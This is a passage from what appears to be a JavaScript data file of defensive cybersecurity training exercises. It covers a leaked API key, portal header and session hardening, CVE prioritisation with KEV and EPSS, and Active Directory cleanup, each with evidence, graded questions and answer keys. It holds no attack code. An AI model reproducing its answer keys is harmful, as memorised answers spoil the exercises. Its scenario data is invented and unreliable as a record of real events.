        kind: "table",
        lesson: 4,
        prompt: "Match each shortlisted tool to the problem it finds.",
        columns: ["Tool", "Finds"],
        rows: [
          { id: "semgrep", label: "Semgrep", cells: [{ id: "semgrep", column: "Finds" }] },
          { id: "audit", label: "npm audit / pip-audit", cells: [{ id: "audit", column: "Finds" }] },
          { id: "gitleaks", label: "Gitleaks", cells: [{ id: "gitleaks", column: "Finds" }] },
          { id: "zap", label: "OWASP ZAP baseline against a staging copy", cells: [{ id: "zap", column: "Finds" }] },
        ],
        options: [
          { id: "sast", label: "Risky patterns in source code (SAST)" },
          { id: "sca", label: "Known-vulnerable third-party libraries (SCA)" },
          { id: "secret", label: "Keys and tokens committed to the repository" },
          { id: "dast", label: "Problems in a running application, such as missing headers (DAST)" },
        ],
        answer: { semgrep: "sast", audit: "sca", gitleaks: "secret", zap: "dast" },
        explanation:
          "Lesson 4: SAST reads code without running it, SCA matches libraries to known vulnerabilities, secret scanning looks for committed keys, and DAST tests a running application from outside. Use DAST against your own staging copy, not production.",
      },
      {
        id: "gates",
        kind: "table",
        lesson: 5,
        prompt: "Decide what each result does in the pipeline.",
        columns: ["Result", "Pipeline action"],
        rows: [
          { id: "secret", label: "A live key is found in a commit", cells: [{ id: "secret", column: "Pipeline action" }] },
          { id: "exploited", label: "A dependency with a known-exploited vulnerability and a fix available", cells: [{ id: "exploited", column: "Pipeline action" }] },
          { id: "newhigh", label: "A new high-severity SAST finding in the pull request", cells: [{ id: "newhigh", column: "Pipeline action" }] },
          { id: "low", label: "A low-severity finding in an old module the change does not touch", cells: [{ id: "low", column: "Pipeline action" }] },
        ],
        options: [
          { id: "block", label: "Block the merge or release" },
          { id: "ticket", label: "Do not block; record it in the tracker with an owner and priority" },
          { id: "off", label: "Switch the check off so it stops producing findings" },
          { id: "wait", label: "Hold every release until the yearly penetration test" },
        ],
        answer: { secret: "block", low: "ticket", exploited: "block", newhigh: "block" },
        explanation:
          "Lesson 5: a quality gate should stop real risk without blocking everything. Block on committed secrets, new high-severity findings and known-exploited vulnerable dependencies; track the long tail like any other defect, in the same tracker.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "secrets-dependencies-and-the-supply-chain",
    slug: "respond-to-a-leaked-api-key",
    ticket: {
      id: "INC-4046",
      title: "Respond to a Leaked API Key",
      priority: "High",
      from: "Tomas Novak, Web Team Lead, Northwind Dental Group",
      request:
        "A live API key was committed to a repository. Rotate it, find any other exposure and stop it happening again.",
      requirements: [
        "Use the evidence on this page: the secret scan, the repository history, the provider log and the pipeline file.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "scan",
        title: "Secret scan output (values redacted)",
        kind: "log",
        body:
          "Finding 1  File: config/payments.js   Commit: a41c9e2   Author: dev.kim   Rule: payment-api-key   Secret: sk_live_****REDACTED****\nFinding 2  File: .env.backup          Commit: 7be03d1   Author: dev.kim   Rule: database-password   Secret: ****REDACTED****\nFinding 3  File: docs/notes.md        Commit: 91f6aa0   Author: dev.lee   Rule: generic-token   Secret: example-token-1234 (documented as a sample in the vendor's guide)",
      },
      {
        id: "history",
        title: "Repository facts",
        kind: "note",
        body:
          "Repository: booking-site (private, 14 collaborators, one forked by a contractor)\nFinding 1 committed: 11 December 14:05 UTC. Removed in a later commit the same afternoon. The branch is still in the repository history and in the contractor's fork.\nThe payments key is used by the production booking site to take deposits. The production site reads it from config/payments.js.\nNo secrets manager is in use today. The cloud provider offers a managed secrets service.",
      },
      {
        id: "providerlog",
        title: "Payment provider access log for the key (UTC, documentation addresses)",
        kind: "log",
        body:
          "11 Dec 14:20  create-charge  from 198.51.100.20 (booking web server)   ok\n11 Dec 15:02  create-charge  from 198.51.100.20                          ok\n12 Dec 03:44  list-customers from 203.0.113.77 (not a company address)   ok\n12 Dec 03:45  list-customers from 203.0.113.77                           ok (page 2)\n12 Dec 03:51  create-refund  from 203.0.113.77                           ok",
      },
      {
        id: "pipeline",
        title: "Build workflow (excerpt)",
        kind: "note",
        body:
          "jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: some-org/deploy-action@v2      # mutable tag\n      - run: npm install                      # resolves versions again\n      - run: echo \"Deploying with key $PAYMENTS_KEY\"\nSecrets used by the job: PAYMENTS_KEY (stored key), CLOUD_KEY (stored cloud access key)",
      },
    ],
    parts: [
      {
        id: "howleak",
        kind: "single",
        lesson: 1,
        prompt: "Dev Kim deleted the key in a later commit the same afternoon. How do you treat the key?",
        options: [
          { id: "a", label: "As fixed, because the file no longer contains it" },
          { id: "b", label: "As compromised: history, every clone and fork, and build caches still hold it, so it must be revoked or rotated" },
          { id: "c", label: "As safe, because the repository is private" },
          { id: "d", label: "As safe until someone is seen using it" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: Git history is permanent in practice. Deleting a key in a later commit does not remove it from earlier commits, clones and forks. Treat any secret that reached a repository as compromised.",
      },
      {
        id: "findings",
        kind: "table",
        lesson: 1,
        prompt: "Decide what to do about each scan finding.",
        columns: ["Finding", "Action"],
        rows: [
          { id: "f1", label: "Finding 1: live payment API key in config/payments.js", cells: [{ id: "f1", column: "Action" }] },
          { id: "f3", label: "Finding 3: a sample token printed in the vendor's guide, in docs/notes.md", cells: [{ id: "f3", column: "Action" }] },
          { id: "f2", label: "Finding 2: database password in .env.backup", cells: [{ id: "f2", column: "Action" }] },
        ],
        options: [
          { id: "rotate", label: "Treat as compromised: revoke or rotate it" },
          { id: "fp", label: "Confirm it is a documented sample, record why, and leave it" },
          { id: "ignore", label: "Ignore it because it is old" },
        ],
        answer: { f1: "rotate", f3: "fp", f2: "rotate" },
        explanation:
          "Lesson 1: any real secret that reached the repository is treated as compromised, including the database password in a committed backup file. A documented sample is a false positive, but record the decision so it is not argued again.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 2,
        prompt: "Put the response to the leaked payment key in order.",
        items: [
          { id: "cause", label: "Fix the cause: remove it from code and history, add scanning and a secrets manager" },
          { id: "logs", label: "Find what it could reach and read the provider's logs for use by anyone else" },
          { id: "rotate", label: "Revoke or rotate the key" },
          { id: "deploy", label: "Deploy the new key and confirm the application works" },
        ],
        answer: ["rotate", "deploy", "logs", "cause"],
        explanation:
          "Lesson 2: the incident order is revoke or rotate, then find what it could reach and look in the logs, then remove it from code and history, then fix the cause. Rotate without an outage by creating the second key, deploying it and confirming it works before disabling the first. Revoke first, because the old value may already be copied.",
      },
      {
        id: "logread",
        kind: "multi",
        lesson: 2,
        prompt: "Read the provider log. Choose all the statements the evidence supports.",
        options: [
          { id: "use", label: "Someone other than the booking site used the key on 12 December" },
          { id: "listed", label: "The unfamiliar address listed customers, which may expose customer data" },
          { id: "refund", label: "The unfamiliar address also created a refund, an action the application should be checked for" },
          { id: "safe", label: "The key was never used by anyone except the booking site" },
          { id: "who", label: "The log proves it was dev.kim's contractor who used the key" },
        ],
        answer: ["use", "listed", "refund"],
        explanation:
          "Lesson 2: look in the provider's logs for calls from unfamiliar addresses and actions the application never performs. The calls from 203.0.113.77 are not the booking server's, and they read customers and created a refund. The log does not say who is behind the address, so this becomes an incident to escalate (module 66), not a guess about a person.",
      },
      {
        id: "manager",
        kind: "single",
        lesson: 2,
        prompt: "How should the booking site hold the new key after the rotation?",
        options: [
          { id: "a", label: "In config/payments.js again, but in a private branch" },
          { id: "b", label: "In a secrets manager, read at run time with the application's own identity, with access limited to this secret and rotation planned" },
          { id: "c", label: "In an environment variable shared by every application and environment" },
          { id: "d", label: "In the team chat so everyone can find it" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: a secrets manager stores secrets encrypted, controls who can read them, and fetches them at run time with least privilege. A shared secret for every application means one leak exposes everything, and environment variables are not a secrets manager.",
      },
      {
        id: "dependency",
        kind: "multi",
        lesson: 3,
        prompt: "The audit of the booking site shows a vulnerable package two levels down. Which actions are right? Choose all that apply.",
        options: [
          { id: "transitive", label: "Audit transitive dependencies as well as direct ones" },
          { id: "lock", label: "Use the lockfile and install with npm ci in the pipeline so versions are exactly what was tested" },
          { id: "prioritise", label: "Prioritise by whether the vulnerable function is reachable, whether it is exposed to the internet and whether a fix exists" },
          { id: "force", label: "Run npm audit fix --force and deploy without testing" },
          { id: "dev", label: "Ignore it without checking, because it is probably only a dev dependency" },
        ],
        answer: ["transitive", "lock", "prioritise"],
        explanation:
          "Lesson 3: transitive dependencies are your responsibility, a lockfile makes builds repeatable, and findings are prioritised by reachability, exposure and fix availability. A forced audit fix can install breaking major versions, and a dev dependency is only ignorable after checking that it does not ship.",
      },
      {
        id: "sbom",
        kind: "single",
        lesson: 4,
        prompt: "A new CVE is announced in a library. Tomas asks how an SBOM helps. What is the answer?",
        options: [
          { id: "a", label: "It patches the library automatically" },
          { id: "b", label: "Stored SBOMs list each product's components and versions, so you can answer which products contain the library in minutes instead of days" },
          { id: "c", label: "It proves the library is safe" },
          { id: "d", label: "It replaces the need for dependency scanning" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: an SBOM lists the components inside software, like an ingredients list, and its main use is speed when a new CVE appears. It must be kept current and searchable.",
      },
      {
        id: "pipeline",
        kind: "multi",
        lesson: 5,
        prompt: "Choose the changes that harden the build workflow shown in the evidence.",
        options: [
          { id: "pin", label: "Pin the deploy action to a full commit SHA instead of the mutable tag v2" },
          { id: "ci", label: "Use npm ci so the lockfile controls versions" },
          { id: "mask", label: "Stop printing the key in the build log, and mask secrets" },
          { id: "oidc", label: "Replace the stored cloud key with short-lived OIDC federation, and give the job only the permissions it needs" },
          { id: "forks", label: "Let pull requests from untrusted forks run with access to secrets so they can be tested" },
        ],
        answer: ["pin", "ci", "mask", "oidc"],
        explanation:
          "Lesson 5: a tag can be moved to malicious code, so pin to a commit; use the lockfile; keep secrets out of logs; prefer short-lived OIDC tokens to stored cloud keys and least-privilege permissions. Never let an untrusted fork's pull request run with access to secrets.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "web-application-defences",
    slug: "harden-the-customer-portal",
    ticket: {
      id: "CHG-4044",
      title: "Harden the Customer Portal",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead",
      request:
        "The portal passed its code review, but its headers and session cookies are weak. Tell us what to change and how to prove it worked.",
      requirements: [
        "Use the evidence on this page: Tomas's note, the response headers, the session cookie and the WAF settings.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tomas's note",
        kind: "email",
        body:
          "Subject: Portal hardening\n\nHi,\nThe portal at portal.example.com is ours and the test copy is portal-test.example.com. A review says the app code is fine but the browser-side and session protections are thin. We would like to fix the cheap things first without breaking checkout. We also want proof for the change ticket.\nThanks, Tomas",
      },
      {
        id: "headers",
        title: "Response headers from the home page (curl -sI, before the change)",
        kind: "log",
        body:
          "HTTP/2 200\ncontent-type: text/html; charset=utf-8\nserver: nginx\nset-cookie: sid=1234567890; Path=/\n\n(no Strict-Transport-Security, no Content-Security-Policy, no X-Content-Type-Options, no Referrer-Policy)",
      },
      {
        id: "session",
        title: "Session behaviour found in the test copy",
        kind: "table",
        body:
          "Check | Result\nCookie flags | Path=/ only; no Secure, HttpOnly or SameSite\nSession id after login | Same value as before login\nIdle timeout | None; sessions last until the browser closes\nLogout | Removes the cookie in the browser; the server still accepts the old id\nLogin attempts | No limit",
      },
      {
        id: "waf",
        title: "Edge and WAF facts",
        kind: "note",
        body:
          "There is no WAF today. The network team can place one in front of the portal. The origin server's address is public and answers requests directly. One checkout script is loaded from a payment provider's domain. The search box passes its text to the database, and the developers need three weeks to rewrite it.",
      },
    ],
    parts: [
      {
        id: "layers",
        kind: "table",
        lesson: 1,
        prompt: "Which layer should fix each problem? Pick one layer for every cell.",
        columns: ["Layer"],
        rows: [
          { id: "search", label: "The search box builds a database query from the typed text", cells: [{ id: "search", column: "Layer" }] },
          { id: "hsts", label: "Browsers are not told to use only HTTPS", cells: [{ id: "hsts", column: "Layer" }] },
          { id: "guess", label: "Anyone can try unlimited passwords on the login", cells: [{ id: "guess", column: "Layer" }] },
        ],
        options: [
          { id: "code", label: "Code: parameterised queries and server-side validation" },
          { id: "headers", label: "Security headers set at the web server or proxy" },
          { id: "rate", label: "Rate limiting, by account as well as by address" },
          { id: "browser", label: "Validation in the browser only" },
        ],
        answer: { search: "code", hsts: "headers", guess: "rate" },
        explanation:
          "Lesson 1: input handling needs a code change, headers are a quick server-level fix and rate limiting slows password guessing. Validation in the browser is for convenience only, because an attacker can skip the page.",
      },
      {
        id: "hsts",
        kind: "single",
        lesson: 2,
        prompt: "Tomas wants HSTS added. Which choice is safest?",
        options: [
          { id: "a", label: "Add Strict-Transport-Security with a short max-age such as 300, check everything works over HTTPS, then raise it to 31536000" },
          { id: "b", label: "Add max-age=31536000 with includeSubDomains and preload straight away" },
          { id: "c", label: "Add it to the home page only" },
          { id: "d", label: "Skip it, because the site has a certificate" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: start with a short max-age and raise it once everything works. Preload is hard to undo and needs every subdomain on HTTPS, and headers must be on every response, not just the home page.",
      },
      {
        id: "csp",
        kind: "single",
        lesson: 2,
        prompt: "The checkout loads one script from the payment provider. How should the Content-Security-Policy be introduced?",
        options: [
          { id: "a", label: "Start with Content-Security-Policy-Report-Only, list the payment provider's domain, fix what the reports show, then enforce" },
          { id: "b", label: "Enforce a policy copied from the internet today" },
          { id: "c", label: "Allow everything with * and 'unsafe-inline' so errors disappear" },
          { id: "d", label: "Do not use CSP because it can break a working site" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: report-only mode shows what a policy would block without blocking it. Copying a policy untested can stop the site's own scripts, and * with 'unsafe-inline' removes the protection.",
      },
      {
        id: "headers-set",
        kind: "multi",
        lesson: 2,
        prompt: "Which headers belong in the first change? Choose all that apply.",
        options: [
          { id: "hsts", label: "Strict-Transport-Security" },
          { id: "nosniff", label: "X-Content-Type-Options: nosniff" },
          { id: "ref", label: "Referrer-Policy: strict-origin-when-cross-origin" },
          { id: "frame", label: "A frame-ancestors directive in the CSP, to stop clickjacking" },
          { id: "unsafe", label: "A CSP that allows 'unsafe-inline' scripts everywhere" },
          { id: "server", label: "A header that disables HTTPS for old browsers" },
        ],
        answer: ["hsts", "nosniff", "ref", "frame"],
        explanation:
          "Lesson 2: these headers are cheap and work for every visitor. frame-ancestors stops clickjacking, and 'unsafe-inline' for scripts undoes much of what CSP gives you.",
      },
      {
        id: "cookie",
        kind: "single",
        lesson: 3,
        prompt: "Which Set-Cookie line is the right fix for the session cookie?",
        options: [
          { id: "a", label: "Set-Cookie: __Host-session=<random>; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600" },
          { id: "b", label: "Set-Cookie: sid=1234567890; Path=/; HttpOnly" },
          { id: "c", label: "Set-Cookie: sid=jsmith; Path=/; Secure; SameSite=None" },
          { id: "d", label: "Set-Cookie: role=admin; Path=/" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: Secure keeps it on HTTPS, HttpOnly hides it from scripts, SameSite limits cross-site sending and the __Host- prefix locks it to one host. Setting HttpOnly but forgetting Secure, or building the id from a username, are the mistakes to avoid.",
      },
      {
        id: "session",
        kind: "multi",
        lesson: 3,
        prompt: "Which session changes does the test copy need? Choose all that apply.",
        options: [
          { id: "new", label: "Issue a new session id at login to stop session fixation" },
          { id: "idle", label: "Add an idle timeout and an absolute timeout" },
          { id: "destroy", label: "Destroy the session on the server at logout" },
          { id: "mfa", label: "Offer multi-factor authentication and ask for the password again before sensitive actions" },
          { id: "url", label: "Put the session id in the URL so it survives cookie blockers" },
          { id: "keep", label: "Keep the same id after login so users stay signed in" },
        ],
        answer: ["new", "idle", "destroy", "mfa"],
        explanation:
          "Lesson 3: a new id at login, idle and absolute timeouts, server-side destruction at logout and MFA are the controls. Session ids never go in URLs, where they end up in logs.",
      },
      {
        id: "waf-rollout",
        kind: "order",
        lesson: 4,
        prompt: "Put the WAF rollout in order.",
        items: [
          { id: "block", label: "Switch the rules to blocking mode" },
          { id: "review", label: "Collect a week of logs and review which rules fired" },
          { id: "origin", label: "Make sure the origin server only accepts traffic that comes through the WAF" },
          { id: "detect", label: "Place the WAF in front of the portal in detection-only mode" },
          { id: "exceptions", label: "Add narrow, documented exceptions for legitimate traffic" },
        ],
        answer: ["detect", "origin", "review", "exceptions", "block"],
        explanation:
          "Lesson 4: detection-only first, read the logs, add narrow documented exceptions, then block. The origin must not be reachable directly, or attackers can bypass the WAF. A WAF rule for the search box is only a compensating control until the code is fixed.",
      },
      {
        id: "verify",
        kind: "multi",
        lesson: 5,
        prompt: "How should the team prove the change worked? Choose all that apply.",
        options: [
          { id: "curl", label: "Run curl -sI against the portal and save the headers and Set-Cookie before and after" },
          { id: "paths", label: "Check login, error and API paths as well as the home page, and that checkout still works" },
          { id: "baseline", label: "Run a passive baseline scan against the test copy, which the team owns" },
          { id: "pipeline", label: "Re-run the checks in the release pipeline so a missing header fails the build" },
          { id: "attack", label: "Run attack tools against the live site without telling anyone" },
          { id: "done", label: "Report it as done with no saved evidence" },
        ],
        answer: ["curl", "paths", "baseline", "pipeline"],
        explanation:
          "Lesson 5: keep before-and-after evidence, test the protected paths and that the site still works, use passive scans on systems you own and re-run the checks so a regression is caught. Never test without authorisation.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "cve-cvss-and-risk-based-prioritisation",
    slug: "prioritise-200-findings",
    ticket: {
      id: "REQ-4041",
      title: "Prioritise 200 Findings",
      priority: "High",
      from: "Ines Duarte, Infrastructure Manager",
      request:
        "The scan found 200 findings and we have time to fix about thirty. Rank them so we fix the riskiest first, and explain how you did it.",
      requirements: [
        "Use the evidence on this page: Ines's note, an extract of the findings with their exploit data, the asset list and the scan's CVE entry.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ines's note",
        kind: "email",
        body:
          "Subject: 200 findings\n\nHi,\nThe scanner gave us 200 findings and the board wants them all gone. We can fix about thirty before the end of the month. Last time we sorted by CVSS and fixed the criticals first, and the one that got us a call from the auditor was a medium. Please rank them and tell me in plain words why the order is what it is.\nThanks, Ines",
      },
      {
        id: "findings",
        title: "Extract of the findings (all identifiers are made up)",
        kind: "table",
        body:
          "Finding | CVE | CVSS (v3.1 base) | On KEV | EPSS | Host\nF1 | CVE-2026-10001 | 9.8 | No | 0.01 | LAB-04\nF2 | CVE-2026-10002 | 7.5 | Yes | 0.92 | WEB-01\nF3 | CVE-2026-10003 | 8.8 | No | 0.45 | FIN-02\nF4 | CVE-2026-10004 | 6.5 | No | 0.02 | HR-05\nF5 | CVE-2026-10005 | 9.1 | No | 0.03 | WEB-01",
      },
      {
        id: "assets",
        title: "Asset list",
        kind: "table",
        body:
          "Host | Role | Exposure | Criticality | Notes\nWEB-01 | Customer portal | Internet-facing | High | Holds customer data\nFIN-02 | Finance file server | Internal, many users | High | Payroll files\nHR-05 | HR workstation | Internal | Medium | -\nLAB-04 | Spare test server | Isolated network segment | Low | Planned for retirement\nDB-01 | Orders database | Internal only | High | Only WEB-01 can reach it",
      },
      {
        id: "cve",
        title: "Record for CVE-2026-10003 (made up)",
        kind: "note",
        body:
          "Product: ExampleShare 3.1.0 to 3.1.7\nType: Improper input validation (CWE-20)\nCondition: Remote, needs a valid user account, only if the optional preview service is enabled\nVector: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H\nFix: Upgrade to 3.1.8, or disable the preview service\nReference: Vendor advisory ES-2026-031",
      },
    ],
    parts: [
      {
        id: "cve-questions",
        kind: "multi",
        lesson: 1,
        prompt: "Before ranking F3, which questions should you answer from its CVE record? Choose all that apply.",
        options: [
          { id: "run", label: "Do we run ExampleShare, and which version?" },
          { id: "pre", label: "What must be true for the flaw to be used, such as a login or the preview service being on?" },
          { id: "fix", label: "What fix or mitigation does the vendor advisory give?" },
          { id: "id", label: "Record the CVE id in the ticket so every team names the same flaw" },
          { id: "score", label: "Does the CVE number itself tell us how severe it is?" },
          { id: "title", label: "Is the title alone enough to decide?" },
        ],
        answer: ["run", "pre", "fix", "id"],
        explanation:
          "Lesson 1: a CVE is only a name. Read the affected versions, the conditions and the fix, and use the id so every tool and team refers to the same flaw. The record carries no score, and the title alone is not enough.",
      },
      {
        id: "vector",
        kind: "single",
        lesson: 2,
        prompt: "Read the vector in the CVE record for F3. What does it tell you?",
        options: [
          { id: "a", label: "Reachable over the network, low complexity, a low-privilege login needed, no user action, and high impact on confidentiality, integrity and availability" },
          { id: "b", label: "Needs physical access to the server and no login" },
          { id: "c", label: "Reachable over the network with no login and no user action" },
          { id: "d", label: "Needs a user to click a link and has low impact" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: AV:N is network, AC:L low complexity, PR:L a low-privilege login, UI:N no user action and C:H/I:H/A:H high impact on all three. Reading the vector tells you why the number is what it is.",
      },
      {
        id: "cvss-limits",
        kind: "multi",
        lesson: 2,
        prompt: "Why did sorting by CVSS fail last time? Choose all that apply.",
        options: [
          { id: "likely", label: "The base score says how bad a flaw could be, not how likely it is to be used" },
          { id: "system", label: "It does not know the system: the same flaw on an isolated test box and on an internet-facing server differs in risk" },
          { id: "cluster", label: "Many flaws bunch at High and Critical, so the score does not separate them" },
          { id: "sources", label: "Different sources and versions can give different scores for the same CVE" },
          { id: "risk", label: "CVSS is a measure of risk, so the highest score is always the biggest risk" },
          { id: "wrong", label: "CVSS scores are random and should never be used" },
        ],
        answer: ["likely", "system", "cluster", "sources"],
        explanation:
          "Lesson 2: CVSS measures technical severity, not risk. It is a good starting input and a poor single deciding factor.",
      },
      {
        id: "signals",
        kind: "table",
        lesson: 3,
        prompt: "What does the exploit data say about each finding? Pick one reading for every cell.",
        columns: ["Reading"],
        rows: [
          { id: "f1", label: "F1: CVSS 9.8, not on KEV, EPSS 0.01", cells: [{ id: "f1", column: "Reading" }] },
          { id: "f2", label: "F2: CVSS 7.5, on KEV, EPSS 0.92", cells: [{ id: "f2", column: "Reading" }] },
          { id: "f3", label: "F3: CVSS 8.8, not on KEV, EPSS 0.45", cells: [{ id: "f3", column: "Reading" }] },
        ],
        options: [
          { id: "now", label: "Already exploited in the wild: top priority" },
          { id: "low", label: "No known use and a very low chance, so a high score alone does not make it urgent" },
          { id: "watch", label: "Not known to be exploited, but likely enough to watch and fix soon" },
          { id: "safe", label: "Safe, because it is not on KEV" },
        ],
        answer: { f1: "low", f2: "now", f3: "watch" },
        explanation:
          "Lesson 3: KEV says a flaw is already being used, EPSS predicts the chance of use in the next 30 days. A High flaw on KEV is more urgent than a Critical one with a very low EPSS score. Missing from KEV is not proof of safety.",
      },
      {
        id: "context",
        kind: "table",
        lesson: 4,
        prompt: "Add business context. Pick the tier each finding belongs in, using the tiers in the lessons.",
        columns: ["Tier"],
        rows: [
          { id: "f2", label: "F2 on WEB-01: KEV, internet-facing, customer data", cells: [{ id: "f2", column: "Tier" }] },
          { id: "f3", label: "F3 on FIN-02: high EPSS, internal, many users, payroll files", cells: [{ id: "f3", column: "Tier" }] },
          { id: "f1", label: "F1 on LAB-04: Critical, but isolated, low value and due for retirement", cells: [{ id: "f1", column: "Tier" }] },
        ],
        options: [
          { id: "t1", label: "Tier 1: fix in days" },
          { id: "t2", label: "Tier 2: fix within 30 days" },
          { id: "t3", label: "Tier 3: next maintenance cycle, or retire the system" },
        ],
        answer: { f2: "t1", f3: "t2", f1: "t3" },
        explanation:
          "Lesson 4: a KEV match on an internet-facing system with customer data is Tier 1; a likely flaw on an internal system many people use is Tier 2; a Critical score on an isolated, low-value box that is being retired goes last, and retiring the system removes the finding.",
      },
      {
        id: "owner-questions",
        kind: "multi",
        lesson: 4,
        prompt: "F5 (CVSS 9.1, EPSS 0.03) is also on WEB-01. Which facts about the surrounding systems make it matter more than its exploit data suggests? Choose all that apply.",
        options: [
          { id: "path", label: "WEB-01 is the only system that can reach DB-01, so an attacker on it is closer to the orders database" },
          { id: "exposed", label: "WEB-01 is internet-facing, so anyone can try" },
          { id: "data", label: "WEB-01 holds customer data" },
          { id: "control", label: "Check whether a compensating control, such as a firewall rule or a disabled feature, already lowers the risk" },
          { id: "internal", label: "Internal systems are always safe, so exposure can be ignored" },
          { id: "score", label: "Its CVSS score is the only input that matters" },
        ],
        answer: ["path", "exposed", "data", "control"],
        explanation:
          "Lesson 4: exposure, data sensitivity and attack path raise priority, and a compensating control may justify a later date but never ignoring the flaw. Internal does not mean safe.",
      },
      {
        id: "list",
        kind: "multi",
        lesson: 5,
        prompt: "What should the ranked list for Ines contain? Choose all that apply.",
        options: [
          { id: "clean", label: "Findings cleaned first: duplicates and false positives removed and findings grouped by fix" },
          { id: "thirty", label: "Thirty items, with a note of what is next" },
          { id: "why", label: "For each item: what, where, one sentence on why it is ranked there, the owner, the fix and a due date" },
          { id: "notlisted", label: "What is not on the list and why, with any accepted risk following the exception process" },
          { id: "all", label: "All 200 findings in one list" },
          { id: "cvss", label: "A ranking by CVSS alone, with no reasons" },
        ],
        answer: ["clean", "thirty", "why", "notlisted"],
        explanation:
          "Lesson 5: clean and group, keep the list short and finite, give reasons, owners and dates, and show what was left out and why. Two hundred items is not a plan, and a ranking without reasons is not trusted.",
      },
      {
        id: "method",
        kind: "order",
        lesson: 5,
        prompt: "Put the work in order.",
        items: [
          { id: "rescan", label: "Rescan after the fixes and update the list as new KEV entries arrive" },
          { id: "tiers", label: "Add exposure, criticality and compensating controls, then sort into tiers" },
          { id: "clean", label: "Clean the findings: remove duplicates and false positives and group by fix" },
          { id: "signals", label: "Add the CVSS, KEV and EPSS columns" },
          { id: "write", label: "Agree the method with Ines, then write the top thirty with reasons, owners and dates" },
        ],
        answer: ["clean", "signals", "tiers", "write", "rescan"],
        explanation:
          "Lessons 4 and 5: clean first, add severity and exploit signals, add business context, agree the method before sharing the list, then rescan and update because a new KEV entry can change the order overnight.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "directory-and-active-directory-security",
    slug: "reduce-active-directory-risk",
    ticket: {
      id: "CHG-4047",
      title: "Reduce Active Directory Risk",
      priority: "High",
      from: "Marcus Lee, Internal Auditor",
      request:
        "The audit found 40 domain admins and stale service accounts. Reduce the risk and add monitoring.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the audit findings and the service account list.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: AD audit result\n\nHi,\nOur domain is corp.example. The audit counted 40 members in Domain Admins, several service accounts with old passwords, and no alert when anyone is added to a privileged group. I want a plan that cuts the risk without stopping the business, and a monitoring list I can show the board.\nThanks, Marcus",
      },
      {
        id: "findings",
        title: "Audit findings",
        kind: "table",
        body:
          "Finding | Detail\nDomain Admins | 40 members, including 9 help desk staff and 3 people who left\nAdmin accounts | Administrators use one account for email and for domain work\nNTLM | No audit of NTLM use; NTLMv1 not restricted\nAudit log retention on DCs | 3 days\nGroup change alerts | None",
      },
      {
        id: "service",
        title: "Service accounts with an SPN",
        kind: "table",
        body:
          "Account | Password last set | Notes\nsvc-sql | 2019 | In Domain Admins; password never expires\nsvc-backup | 2021 | Domain Admins; used by the backup server\nsvc-web | 2018 | Standard user; runs the intranet\nsvc-print | 2020 | Standard user; the owner left in 2022",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Marcus asks why the directory gets more attention than an ordinary file server. What is the best answer?",
        options: [
          { id: "a", label: "The domain controllers hold the password hashes for every account, and many systems trust AD, so a compromise of the directory is a compromise of the organisation." },
          { id: "b", label: "Domain controllers are expensive to replace." },
          { id: "c", label: "AD holds only the user list, but auditors like to check it." },
          { id: "d", label: "AD has more software flaws than other systems." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: DCs hold the password hashes, and file servers, email and synced cloud sign-in all trust AD. Most weaknesses are misconfigurations that build up over time, such as too many privileged accounts, not software flaws.",
      },
      {
        id: "kerberos",
        kind: "order",
        lesson: 2,
        prompt: "Put a normal Kerberos sign-in and service access in order.",
        items: [
          { id: "service", label: "The user presents the service ticket to the service" },
          { id: "tgs", label: "The user presents the TGT and asks for a ticket for a service (TGS request)" },
          { id: "as", label: "The user signs in to the KDC on a domain controller (AS request)" },
          { id: "tgt", label: "The KDC replies with a Ticket Granting Ticket" },
          { id: "svcticket", label: "The KDC replies with a service ticket encrypted with a key from the service account's password" },
        ],
        answer: ["as", "tgt", "tgs", "svcticket", "service"],
        explanation:
          "Lesson 2: sign in to get a TGT, use the TGT to ask for a service ticket, then present that ticket to the service. The service ticket is built from the service account's password, which is why weak service account passwords matter.",
      },
      {
        id: "ntlm",
        kind: "single",
        lesson: 2,
        prompt: "The audit found no NTLM audit. What should you do first about NTLM?",
        options: [
          { id: "a", label: "Block NTLM on every server today to remove the risk." },
          { id: "b", label: "Set the Restrict NTLM policies to audit, read the logs to find what still depends on it, then restrict, and disable NTLMv1." },
          { id: "c", label: "Leave it alone because Kerberos is always secure." },
          { id: "d", label: "Delete the clients that use NTLM." },
        ],
        answer: "b",
        explanation:
          "Lesson 2: audit before you restrict, so you find old applications that depend on NTLM instead of breaking them. NTLMv1 is the weaker version and should be disabled.",
      },
      {
        id: "paths",
        kind: "table",
        lesson: 3,
        prompt: "Match each service account in the list to the problem and the best fix. Pick one fix for every cell.",
        columns: ["Best fix"],
        rows: [
          { id: "sql", label: "svc-sql: SPN, password from 2019, Domain Admins member (Kerberoasting risk)", cells: [{ id: "sql", column: "Best fix" }] },
          { id: "web", label: "svc-web: SPN, standard user, runs on one web server, password from 2018", cells: [{ id: "web", column: "Best fix" }] },
          { id: "print", label: "svc-print: SPN, the owner left, no known use", cells: [{ id: "print", column: "Best fix" }] },
        ],
        options: [
